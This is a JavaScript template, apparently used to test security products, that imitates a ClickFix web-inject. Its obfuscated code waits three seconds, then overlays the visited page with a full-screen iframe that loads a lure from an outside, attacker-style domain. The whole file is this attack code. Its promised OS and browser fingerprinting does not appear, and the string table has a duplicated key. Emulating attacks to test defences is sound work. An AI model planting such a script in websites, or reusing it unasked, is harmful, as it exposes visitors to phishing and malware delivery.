// Template for Protections tests
// This template will be further obfuscated
// Performs OS and browser fingerprinting to only target Chrome/Firefox/Edge on Windows
// CTI references:
//  - https://www.sophos.com/en-us/blog/i-am-not-a-robot-clickfix-used-to-deploy-stealc-and-qilin

const LETTER5="C",LETTER2="r",LETTER8="d",LETTER10="g",LETTER3="o",LETTER1="f",LETTER4="m",
    LETTER6="h",LETTER7="a",LETTER11="t",LETTER9="e",
    FROMCHARCODE_STR_PLACEHOLDER=LETTER1+LETTER2+LETTER3+LETTER4+LETTER5+LETTER6+LETTER7+LETTER2+LETTER5+LETTER3+LETTER8+LETTER9,
    GET_STR_PLACEHOLDER=LETTER10+LETTER9+LETTER11,
    NUMBER0=0,NUMBER26=26,NUMBER97=97;
const OBF_STRING_MAP=new Map([
    // OS success placeholder
    [0x01,OBF"_0xb88f3179857d"OBF],
    // browser success placeholder
    [0x02,OBF"_0xb88f3179857c"OBF],
    [0x03,OBF" Edg/"OBF],
    // OS failure placeholder
    [0x04,OBF"_0xb88f3179857e"OBF],
    [0x05,OBF"Windows NT"OBF],
    // browser failure placeholder
    [0x06,OBF"_0xb88f3179857f"OBF],
    [0x07,OBF" Firefox/"OBF],
    [0x07,OBF"userAgent"OBF],
    [0x09,OBF"indexOf"OBF],
    [0x0a,OBF" Chrome/"OBF],
    [0x0b,OBF"setTimeout"OBF],
    [0x0c,""],
    [0x0d,OBF"verification-flow"OBF],
    [0x0e,OBF"src"OBF],
    [0x0f,OBF"id"OBF],
    [0x10,OBF"iframe"OBF],
    [0x11,OBF"width:100vw; height:100vh; border:none; position:absolute; background:white; top:0; left:0;"OBF],
    [0x12,OBF"body"OBF],
    [0x13,OBF"createElement"OBF],
    [0x14,OBF"style"OBF],
    [0x15,OBF"http://drgrantdigsitefindings.com/index.php?"OBF],
    [0x16,OBF"visible"OBF],
    [0x17,OBF"hidden"OBF],
    [0x18,OBF"documentElement"OBF],
    [0x19,OBF"getElementById"OBF],
    [0x1a,OBF"overflow"OBF],
    [0x1b,OBF"removeChild"OBF],
    [0x1c,OBF"appendChild"OBF],
    [0x1d,OBF"scrollTop"OBF],
    [0x1e,OBF"verification-flow"OBF],
    [0x1f,OBF"parentNode"OBF],
    [0x20,OBF"fromCharCode"OBF],
    [0x21,OBF"random"OBF],
    [0x22,OBF"floor"OBF]
]);
function FetchString_func(FetchString_param){
    // return OBF_STRING_MAP.get(FetchString_param)
    return OBF_STRING_MAP[GET_STR_PLACEHOLDER](FetchString_param);
}

function GenerateRandomString_func(){
    // var retRandomStr="",loopLimit=9
    var retRandomStr=FetchString_func(0x0c),loopLimit=9;
    for (let loop_ctr=NUMBER0;loop_ctr<loopLimit;loop_ctr++){
        // retRandomStr += String.fromCharCode(97 + Math.floor(Math.random() * 26));
        retRandomStr+=String[FetchString_func(0x20)](NUMBER97+Math[FetchString_func(0x22)](Math[FetchString_func(0x21)]()*NUMBER26));
    }
    return retRandomStr;
}

function CreateIframe_func(IframeSrcVar){
    // sets iframe to pull from attacker-controlled site and display
    // it over the current webpage
    // const ClickFixIframe=document.createElement("iframe");
    // ClickFixIframe.src=IframeSrcVar,
    // ClickFixIframe.style="width:100vw; height:100vh; border:none; position:absolute; background:white; top:0; left:0;";
    // ClickFixIframe.id="verification-flow";
    const ClickFixIframe=document[FetchString_func(0x13)](FetchString_func(0x10));
    ClickFixIframe[FetchString_func(0x0e)]=IframeSrcVar,
    ClickFixIframe[FetchString_func(0x14)]=FetchString_func(0x11);
    ClickFixIframe[FetchString_func(0x0f)]=FetchString_func(0x0d);
    
    // document.body.scrollTop=document.documentElement.scrollTop=0
    document[FetchString_func(0x12)][FetchString_func(0x1d)]=document[FetchString_func(0x18)][FetchString_func(0x1d)]=NUMBER0;
    // document.body.appendChild(iframe)
    document[FetchString_func(0x12)][FetchString_func(0x1c)](ClickFixIframe);
    // document.body.style.overflow='hidden'
    document[FetchString_func(0x12)][FetchString_func(0x14)][FetchString_func(0x1a)]=FetchString_func(0x17);
}

function ClearIframe_func(){
    // var iframeElement=document.getElementById("verification-flow");
    var iframeElement=document[FetchString_func(0x19)](FetchString_func(0x1e));
    // iframeElement.parentNode.removeChild(iframeElement);
    iframeElement[FetchString_func(0x1f)][FetchString_func(0x1b)](iframeElement);
    // document.body.style.overflow='visible'
    document[FetchString_func(0x12)][FetchString_func(0x14)][FetchString_func(0x1a)]=FetchString_func(0x16);
}

// Request additional content from http://drgrantdigsitefindings.com/index.php?<random ID>
const randomIdentifier=GenerateRandomString_func(),
    additionalContentUrl=FetchString_func(0x15)+randomIdentifier;

delayMs=3000;
window[FetchString_func(0x0b)](()=>{
    CreateIframe_func(additionalContentUrl);
},delayMs);

